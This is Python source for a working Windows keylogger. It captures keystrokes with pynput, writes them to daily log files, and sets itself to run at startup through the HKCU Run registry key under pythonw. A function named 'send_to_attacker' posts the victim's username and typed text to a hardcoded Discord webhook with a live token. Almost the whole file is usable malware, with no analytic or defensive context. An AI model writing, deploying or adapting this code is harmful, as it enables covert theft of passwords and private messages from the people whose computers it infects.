from pynput import keyboard
import os
from datetime import datetime
import requests
import winreg as reg
import sys
import getpass

# === CONFIG ===
webhook_url = "https://discord.com/api/webhooks/1434434596165914664/WfC-6rc9_4tvvaF6Lctpci2u8cebHEct37rOlqFbNHDj9RE-DU0LPM4ao-dAdBgNsnN0"

log_folder = os.path.expanduser("~/keylogger")
os.makedirs(log_folder, exist_ok=True)


log = ""
username = getpass.getuser()

def add_to_startup():
    """
    Adds the script to the Windows startup registry.
    """
    try:
        key = reg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key_name = "Keylogger"
        
        # Path to the pythonw executable and the script
        value = f'"{sys.executable.replace("python.exe", "pythonw.exe")}" "{os.path.abspath(__file__)}"'

        with reg.OpenKey(key, key_path, 0, reg.KEY_SET_VALUE) as registry_key:
            reg.SetValueEx(registry_key, key_name, 0, reg.REG_SZ, value)
    except Exception:
        pass

def is_in_startup():
    """
    Checks if the script is already in the startup registry.
    """
    try:
        key = reg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key_name = "Keylogger"

        with reg.OpenKey(key, key_path, 0, reg.KEY_READ) as registry_key:
            reg.QueryValueEx(registry_key, key_name)
        return True
    except FileNotFoundError:
        return False
    except Exception:
        return False

def send_to_attacker(log_data):
    # Generate filename based on current date
    log_file_today = os.path.join(log_folder, f"{datetime.now().strftime('%Y-%m-%d')}.txt")
    
    timestamp = datetime.now().strftime("[%Y-%m-%d %H:%M:%S]")
    full_log = f"{timestamp} {log_data}"

    # Save to local file
    with open(log_file_today, "a") as f:
        f.write(full_log + "\n")

    # Send to Discord webhook
    try:
        payload = {
            "content": f"**User:** {username}\n**Keylog:**\n```{log_data}```"
        }
        requests.post(webhook_url, json=payload)
    except Exception:
        pass

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
            if log:
                send_to_attacker(log)
                log = ""
        elif key == keyboard.Key.tab:
            log += "\t"
        else:
            pass

    if len(log) >= 20:
        send_to_attacker(log)
        log = ""

def on_release(key):
    if key == keyboard.Key.esc:
        return False

if __name__ == "__main__":
    if not is_in_startup():
        add_to_startup()

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
